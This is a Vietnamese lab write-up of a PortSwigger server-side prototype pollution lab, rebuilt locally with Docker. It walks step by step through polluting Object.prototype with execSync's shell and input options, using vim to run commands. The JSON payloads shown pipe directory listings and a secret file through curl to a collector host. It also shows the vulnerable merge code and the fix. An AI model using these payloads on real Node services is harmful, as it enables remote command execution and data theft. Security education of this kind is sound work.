# Lab: Exfiltrating sensitive data via server-side prototype pollution (Bản tiếng Việt)

> **PortSwigger Web Security Academy — EXPERT** · tái hiện white-box (Node.js/Express + Docker)
>
> **Format lab gốc:** `https://YOUR-LAB-ID.web-security-academy.net/`
> **Mục tiêu:** exfiltrate (đánh cắp) nội dung file `/home/carlos/secret` bằng server-side prototype pollution qua gadget `shell`+`input` của `execSync`, rồi nộp secret bằng nút submit trên banner của lab.
> **Tài khoản:** `wiener:peter` — lab này cấp sẵn quyền admin (thuộc tính `isAdmin: true` là OWN property), nên toàn bộ bài học là chuỗi *pollution → RCE → exfiltrate out-of-band*, không phải leo thang đặc quyền.
> **Kiến thức nền:** [Prototype pollution](https://portswigger.net/web-security/prototype-pollution) và [Server-side prototype pollution](https://portswigger.net/web-security/prototype-pollution/server-side).

Bản tái hiện white-box: một app blog Express có lỗ hổng (`server.js`, cổng 4800), một bản đã vá (`secure-server.js`, cổng 4801) và một collector đóng vai Burp Collaborator (`collector.js`, cổng 4802) chạy song song. Bạn pollute `Object.prototype` qua endpoint cập nhật địa chỉ, biến runner "maintenance jobs" thành thực thi lệnh bằng vim, exfiltrate secret của `carlos` về "Collaborator", rồi nộp nó.

---

## 1. TL;DR — chạy nhanh

```bash
docker compose up -d --build
```

| Service | URL | Vai trò |
|---|---|---|
| `lab` | http://localhost:4800 | server **có lỗ hổng** (`server.js`) — tấn công cái này |
| `lab-secure` | http://localhost:4801 | server **đã vá** (`secure-server.js`) — so sánh, xem cách vá |
| `collector` | http://localhost:4802/logs | **Burp Collaborator** bản địa — mọi tương tác OOB đều nằm ở đây |

Đăng nhập tại http://localhost:4800/login với `wiener:peter`, hoặc chạy nguyên chuỗi:

```bash
py tests\verify_exfil.py        # thuần stdlib (urllib + http.cookiejar), in RESULT: SOLVED
```

> ⚠ **Cần ghim đúng phiên bản.** Image là `node:14-alpine` và `package.json` ghim `"express": "4.17.1"` CHÍNH XÁC (không `^`). Express đã vá prototype pollution `json spaces` ở 4.17.4, và Node mới không còn đọc `shell`/`input` của `execSync` qua prototype chain — trên stack hiện đại không gadget nào chạy. Pollution nằm trong bộ nhớ process: `docker compose restart lab` để làm sạch.

---

## 2. Thử thách

App có ba mảnh ghép, đúng như lab thật:

1. **Nguồn prototype pollution** — `POST /my-account/change-address`. Form địa chỉ gửi flat JSON (`{"address_line_1":…,"sessionId":…}`) được `express.json()` parse rồi server merge vào object user của bạn bằng một recursive merge có lỗ hổng. Lab này **không lọc input**: một key `"__proto__"` thô trong body JSON chạy thẳng (`JSON.parse` tạo một data property `__proto__` kiểu OWN, và pattern merge `dst[k] = dst[k] || {}` đưa thẳng nó vào `Object.prototype`).
2. **Sink phát hiện vô hại** — mọi response được phát bởi `res.json()`, thứ stringify theo setting `json spaces` của app. Setting này mặc định undefined và được đọc từ một settings object thường, nên một khi `Object.prototype["json spaces"]` bị pollute thì **mọi response JSON quay về dạng thụt đầu dòng** — một oracle miễn phí chứng minh pollution đã chạy.
3. **Sink thực thi lệnh** — `POST /admin/jobs` ("Run maintenance jobs"). Mỗi task được chạy qua
   `child_process.execSync('node /app/jobs/<task>.js', { cwd: '/home/carlos' })`.
   Options object **không có property `shell`/`input` riêng**, nên Node đọc cả hai qua prototype chain. Pollute `Object.prototype.shell = 'vim'` và `Object.prototype.input = ':! <cmd>\n'` khiến "lệnh" chạy **bên trong vim**, và vim thực thi ex command `:! <cmd>` được gõ vào stdin của nó — tức lệnh shell tùy ý, chạy từ `/home/carlos`.

Vài "khác biệt thực tế" của lab này:

- vim thoát với status 1 sau khi đọc hết input, nên `execSync` **throw** và job bị báo `success: false` — *dù payload đã chạy rồi*. Lab thật cũng vậy: job "fail" trong khi tương tác Collaborator vẫn về.
- Khi chọn cả hai task, payload bắn **hai lần** (mỗi task một `execSync` bị pollute), nên mỗi bước exfil thấy 2 hit giống hệt nhau trên collector.

---

## 3. Giải từng bước (bám sát solution chính thức)

### Bước 1 — đăng nhập và tìm nguồn pollution

Đăng nhập `wiener:peter`, vào *My account* và đổi địa chỉ một lần. Trong proxy history giờ có `POST /my-account/change-address` mang flat JSON. Vào admin panel: **Run maintenance jobs** gửi `{"csrf":…,"sessionId":…,"tasks":["db-cleanup","fs-cleanup"]}` tới `/admin/jobs`.

### Bước 2 — xác nhận pollution bằng `json spaces`

Gửi đổi địa chỉ với raw JSON body:

```json
{"address_line_1":"X","__proto__":{"json spaces":10}}
```

Response JSON quay về **thụt 10 khoảng trắng** — `res.json()` đã kế thừa setting bị pollute. Pollution được xác nhận, hoàn toàn vô hại.

### Bước 3 — chạy baseline maintenance jobs

Gửi `POST /admin/jobs` (chọn cả 2 task) **trước khi** pollute `shell`/`input`:

```json
{"results":[{"description":"Database cleanup","name":"db-cleanup","success":true},
            {"description":"Filesystem cleanup","name":"fs-cleanup","success":true}]}
```

### Bước 4 — probe RCE (bước Burp Collaborator, bản địa)

Pollute prototype với gadget của `execSync`, trỏ vim vào collector (trên lab thật bạn dùng domain Burp Collaborator của mình):

```json
{"address_line_1":"X","__proto__":{"shell":"vim","input":":! curl -d vim-rce-confirmed http://collector:8888/vim-probe\n"}}
```

Gửi lại `POST /admin/jobs`. Kết quả cả hai task lật sang `success: false` (vim thoát 1 → `execSync` throw), **và** collector ghi nhận hit — đọc `http://localhost:4802/logs` (poll vài giây):

```json
[{"time":"2026-10-17T14:48:27.035Z","method":"POST","path":"/vim-probe","body":"vim-rce-confirmed"},
 {"time":"2026-10-17T14:48:29.081Z","method":"POST","path":"/vim-probe","body":"vim-rce-confirmed"}]
```

Hai hit giống nhau = payload đã chạy cho từng maintenance job. Xác nhận RCE.

### Bước 5 — exfiltrate danh sách thư mục

Job chạy với `cwd: /home/carlos`, nên `ls -lah` liệt kê đúng chỗ secret nằm. Piping qua `base64` vì body phải là một khối POST duy nhất (`curl -d @-` đọc stdin và gửi nó làm body request):

```json
{"address_line_1":"X","__proto__":{"shell":"vim","input":":! ls -lah | base64 | curl -d @- http://collector:8888/ls\n"}}
```

`POST /admin/jobs`, rồi decode mục trên collector:

```text
dG90YWwgMTJLCmRyd3hyLXhyLXggMiByb290IHJvb3QgNC4wSyBPY3QgMTcgMTQ6NDggLgpkcnd4ci14ci14…
-> total 12K
   drwxr-xr-x 2 root root 4.0K … .
   drwxr-xr-x 1 root root 4.0K … ..
   -rw-r--r-- 1 root root   29 … secret        ← file đích
```

### Bước 6 — exfiltrate secret

```json
{"address_line_1":"X","__proto__":{"shell":"vim","input":":! cat secret | base64 | curl -d @- http://collector:8888/secret\n"}}
```

`POST /admin/jobs`, decode mục `POST /secret`:

```text
czNjcjN0LXY0bHUzLTlkOGY0YzJiMWE3ZTZkNWY=  ->  s3cr3t-v4lu3-9d8f4c2b1a7e6d5f
```

### Bước 7 — nộp đáp án

`POST /submit-solution` với `answer=s3cr3t-v4lu3-9d8f4c2b1a7e6d5f` → banner hiện **"Solved - congratulations!"**

Transcript thô của cả chuỗi: [evidence/raw-exfil-transcript.txt](evidence/raw-exfil-transcript.txt).

> Verify script replay bước 1–7 và cuối cùng chứng minh bản đã vá miễn nhiễm: trên :4801 cùng payload đó để response compact, job vẫn thành công, và collector **không** ghi nhận hit mới.

### Vì sao vim dùng làm "shell" được

Option `shell` của `execSync` chỉ chấp nhận tên executable (không kèm tham số), program luôn được gọi với `-c "<command>"`, và mọi thứ trong `input` được ghi vào **stdin** của tiến trình con. Vậy "shell" bạn chọn phải (a) chấp nhận việc bị gọi với `-c`, và (b) **nhận lệnh từ stdin**. Shell thật chỉ đọc stdin khi bạn bỏ `-c`… nhưng vim thỏa cả hai:

- vim nhận `node /app/jobs/db-cleanup.js` làm đối số `-c` — vô nghĩa với nó — và khởi động thay chỗ shell;
- `input` sau đó được *gõ vào vim như keystroke*: `:! <cmd>` là ex command của vim "chạy `<cmd>` trong một shell" (vim tạm dừng, thực thi `/bin/sh -c '<cmd>'`, rồi quay lại);
- ký tự `\n` cuối **mô phỏng việc nhấn Enter** — vim chờ bạn xác nhận ex command;
- vim chạm EOF trên stdin và thoát status 1, nên `execSync` throw và job báo fail — *sau khi* lệnh của bạn đã chạy xong.

Đó là toàn bộ mẹo của solution chính thức: `shell: "vim"` + `input: ":! curl …\n"` là một "shell" hai property biến phép ghi prototype pollution thành thực thi lệnh tùy ý.

---

## 4. White-box: code lỗ hổng

**Nguồn pollution** (`server.js` → `POST /my-account/change-address`):

```js
function isMergeable(v) { return v !== null && typeof v === 'object' && !Array.isArray(v); }
function merge(dst, src) {
    for (const k of Object.keys(src)) {
        if (isMergeable(src[k])) { dst[k] = dst[k] || {}; merge(dst[k], src[k]); }
        else { dst[k] = src[k]; }
    }
}

app.post('/my-account/change-address', express.json(), (req, res) => {
    const user = /* … user của session … */;
    merge(user, req.body || {});        // ← KHÔNG lọc key của body
    res.json({ username: user.username, /* … */ isAdmin: !!user.isAdmin });
});
```

Vì sao merge pollute được: `express.json()` dùng `JSON.parse`, thứ tạo một **data property `"__proto__"` OWN** trên body đã parse (bỏ qua setter thông thường). Trong `merge`, key `"__proto__"` khiến `dst["__proto__"]` resolve về `Object.prototype` — truthy — nên object lồng bên trong được merge **ngay vào `Object.prototype`**. (Chính pattern `dst[k] = dst[k] || {}` là lỗ hổng.)

**Sink RCE** (`server.js` → `POST /admin/jobs`):

```js
for (const name of requested) {              // "db-cleanup", "fs-cleanup"
    let success = true;
    try {
        execSync('node /app/jobs/' + name + '.js', { cwd: '/home/carlos' });
        // ^ KHÔNG có `shell` / `input` OWN trong options — Node resolve
        //   cả hai qua prototype chain (đã bị pollute).
    } catch (err) {
        success = false;                      // lần chạy polluted rơi vào đây (vim thoát 1)
    }
    results.push({ description: meta.description, name: name, success: success });
}
```

Luồng dữ liệu:

```
kẻ tấn công  POST /my-account/change-address
             {"address_line_1":"X","__proto__":{"shell":"vim","input":":! cat secret | base64 | curl -d @- http://collector:8888/secret\n"}}
                │
                ▼  express.json() giữ nguyên "__proto__" là data property OWN
             merge(user, body) → dst["__proto__"] = Object.prototype
                │                → Object.prototype.shell  = "vim"
                │                → Object.prototype.input   = ":! cat secret …\n"
                ▼
kẻ tấn công  POST /admin/jobs {"tasks":["db-cleanup","fs-cleanup"],…}
                │
                ▼
             execSync('node /app/jobs/db-cleanup.js', { cwd: '/home/carlos' })
                → options.shell === "vim" (prototype chain) → spawn vim với -c
                → options.input được gõ vào stdin vim → :! chạy /bin/sh -c 'cat secret | base64 | curl -d @- http://collector:8888/secret'
                → collector ghi POST /secret (body base64)
                → vim thoát 1 → execSync throw → results: success:false
                │
                ▼
kẻ tấn công  GET collector /logs → base64-decode → s3cr3t-v4lu3-9d8f4c2b1a7e6d5f
             POST /submit-solution → "Solved - congratulations!"
```

Khai thác cần bốn điều kiện: `__proto__` không lọc trong body JSON + merge đi được vào `Object.prototype` + một lệnh đọc option-object phía sau (`shell`/`input` qua prototype chain) + một program "shell" nhận lệnh qua stdin (vim).

---

## 5. Cách khắc phục

| Tầng | Lỗ hổng | Khắc phục |
|---|---|---|
| `change-address` | recursive merge nhận key tùy ý (`dst[k] = dst[k] || {}`) | chỉ copy **các trường địa chỉ đã biết** qua allowlist (đây là thay đổi duy nhất của `secure-server.js`) |
| Ranh giới JSON | `__proto__` sống sót qua parse thành data property OWN | validate body theo schema; từ chối key `__proto__` / `constructor` / `prototype` |
| `Object.prototype` | có thể mutate toàn cục | `Object.freeze(Object.prototype)` và/hoặc dùng object null-prototype (`Object.create(null)`) cho dictionary không tin cậy |
| options của `execSync` | `shell`/`input` được resolve qua prototype chain | truyền **rõ ràng** `shell`/`input` dạng OWN property (hoặc tránh lệnh string hoàn toàn); không dựng option object kế thừa từ `Object.prototype` |

`secure-server.js` chỉ áp dụng dòng đầu — và một thay đổi đó giết cả chuỗi: không pollution ⇒ không có oracle `json spaces` (response compact) ⇒ maintenance job vẫn chạy dưới `/bin/sh` ⇒ không gì tới được collector. Bạn có thể kiểm chứng bằng chính các payload trên http://localhost:4801 (bước 9 của verify script làm đúng việc đó).

Tham khảo đầy đủ trong hướng dẫn [Preventing prototype pollution vulnerabilities](https://portswigger.net/web-security/prototype-pollution/preventing) của PortSwigger: sanitize key, ngăn thay đổi prototype object, ngăn kế thừa (`Object.create(null)`), và ưu tiên giải pháp an toàn hơn (ví dụ merge của `lodash` hiện đại hoặc `Object.assign` với key trong allowlist).

---

## 6. Checklist học tập

- [ ] Giải thích vì sao key `"__proto__"` trong raw JSON body thành data property OWN, và vì sao `dst[k] = dst[k] || {}` biến nó thành pollution toàn cục.
- [ ] Dùng gadget `json spaces` làm oracle phát hiện vô hại (và biết Express đã vá ở 4.17.4).
- [ ] Giải thích hai property mà `execSync` đọc qua prototype chain, cùng ràng buộc của `shell` (chỉ tên executable, gọi với `-c`) và `input` (ghi vào stdin).
- [ ] Giải thích vì sao vim làm "shell" được, và vì sao cần ký tự `\n` cuối.
- [ ] Giải thích vì sao job báo `success: false` dù exfiltration đã thành công.
- [ ] Exfiltrate danh sách thư mục và secret qua collector, rồi nộp secret.
- [ ] Chứng minh allowlist merge trong `secure-server.js` phá vỡ toàn bộ chuỗi.

---

*Tái hiện white-box cho bộ [PortSwigger Labs write-ups](../../../README.md). Nguồn: PortSwigger Web Security Academy — [Exfiltrating sensitive data via server-side prototype pollution](https://portswigger.net/web-security/prototype-pollution/server-side/lab-exfiltrating-sensitive-data-via-server-side-prototype-pollution).*
